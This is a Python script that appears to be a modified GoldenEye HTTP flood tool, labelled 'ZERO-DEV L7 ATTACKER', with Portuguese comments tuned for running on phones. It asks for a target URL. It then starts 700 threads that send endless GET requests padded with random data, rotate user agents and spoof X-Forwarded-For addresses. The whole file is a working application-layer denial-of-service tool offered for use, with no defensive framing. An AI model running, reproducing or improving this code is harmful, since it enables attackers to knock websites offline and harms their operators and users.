#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import datetime
import sys
import urllib.parse
import random
import time
import threading  # Mudança principal: Threads consomem MUITO menos RAM
import http.client as HTTPCLIENT
from colorama import init, Fore, Style

init(autoreset=True)

# Configurações otimizadas para Mobile
DEFAULT_WORKERS = 100  # Com Threads, você pode usar mais workers!
DEFAULT_SOCKETS = 20
JOIN_TIMEOUT = 1.0

def print_logo():
    logo = f"""
{Fore.RED} ███████╗███████╗██████╗  ██████╗     ██████╗ ███████╗██╗   ██╗
 ╚══███╔╝██╔════╝██╔══██╗██╔═══██╗   ██╔══██╗██╔════╝██║   ██║
   ███╔╝ █████╗  ██████╔╝██║   ██║   ██║  ██║█████╗  ██║   ██║
  ███╔╝  ██╔══╝  ██╔══██╗██║   ██║   ██║  ██║██╔══╝  ╚██╗ ██╔╝
 ███████╗███████╗██║  ██║╚██████╔╝   ██████╔╝███████╗ ╚████╔╝
 ╚══════╝╚══════╝╚═╝  ╚═╝ ╚═════╝    ╚═════╝ ╚══════╝  ╚═══╝
{Fore.YELLOW}                 >>> V1 · BY KEINDEV <<<
{Style.RESET_ALL}"""
    print(logo)

def clear_screen():
    import os
    os.system('cls' if os.name == 'nt' else 'clear')

class GoldenEye:
    def __init__(self, url, workers=DEFAULT_WORKERS, sockets=DEFAULT_SOCKETS):
        self.url = url
        self.nr_workers = workers
        self.nr_sockets = sockets
        self.counter = [0, 0]  # [sucessos, falhas]
        self.lock = threading.Lock() # Para evitar conflitos na memória
        self.workersQueue = []

    def fire(self):
        print(f"{Fore.GREEN}Starting High-Power Threaded Attack...{Style.RESET_ALL}")
        for i in range(self.nr_workers):
            try:
                # Usando Thread em vez de Process para salvar sua RAM
                t = threading.Thread(target=self.launch_worker)
                t.daemon = True
                self.workersQueue.append(t)
                t.start()
                time.sleep(0.05) # Delay curto para estabilidade
            except Exception as e:
                print(f"{Fore.RED}Worker error: {e}{Style.RESET_ALL}")
        
        print(f"{Fore.YELLOW}Attack active. RAM usage minimized.{Style.RESET_ALL}")
        self.monitor()

    def launch_worker(self):
        worker = Laser(self.url, self.nr_sockets, self.counter, self.lock)
        worker.run()

    def monitor(self):
        try:
            while True:
                time.sleep(1)
                sent = self.counter[0]
                failed = self.counter[1]
                print(f"\r{Fore.GREEN}Sent: {sent}  {Fore.RED}Failed: {failed}{Style.RESET_ALL}", end='')
        except KeyboardInterrupt:
            print(f"\n{Fore.RED}Stopping attack...{Style.RESET_ALL}")
            sys.exit(0)

class Laser:
    def __init__(self, url, nr_sockets, counter, lock):
        self.url = url
        self.nr_socks = nr_sockets
        self.counter = counter
        self.lock = lock
        
        parsed = urllib.parse.urlparse(url)
        self.ssl = parsed.scheme == 'https'
        self.host = parsed.hostname
        self.port = parsed.port or (443 if self.ssl else 80)
        self.path = parsed.path or '/'
        self.useragents = [
            'Mozilla/5.0 (Android 11; Mobile; rv:88.0) Gecko/88.0 Firefox/88.0',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'
        ]

    def build_heavy_block(self, size):
        # Aumenta o peso dos dados enviados (KB)
        chars = 'abcdefghijklmnopqrstuvwxyz0123456789'
        return ''.join(random.choice(chars) for _ in range(size))

    def run(self):
        while True:
            try:
                if self.ssl:
                    conn = HTTPCLIENT.HTTPSConnection(self.host, self.port, timeout=5)
                else:
                    conn = HTTPCLIENT.HTTPConnection(self.host, self.port, timeout=5)
                
                # Payload maior para forçar o servidor (Aumento de KB)
                heavy_query = f"?q={self.build_heavy_block(20)}&data={self.build_heavy_block(40)}"
                headers = {
                    'User-Agent': random.choice(self.useragents),
                    'Cache-Control': 'no-cache',
                    'Accept-Encoding': 'gzip, deflate',
                    'Connection': 'keep-alive',
                    'X-Forwarded-For': f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
                }
                
                conn.request("GET", self.path + heavy_query, headers=headers)
                resp = conn.getresponse()
                resp.read()
                
                with self.lock:
                    self.counter[0] += 1
                conn.close()
            except:
                with self.lock:
                    self.counter[1] += 1

def main():
    clear_screen()
    print_logo()
    print(f"{Fore.CYAN}--- ZERO-DEV L7 ATTACKER ---{Style.RESET_ALL}\n")
    target = input("Target URL (http/https): ").strip()
    if not target.startswith("http"):
        print("Invalid URL!")
        return

    # Com Threads, 100 workers é seguro para a maioria dos celulares
    goldeneye = GoldenEye(target, workers=700, sockets=500)
    goldeneye.fire()

if __name__ == "__main__":
    main()
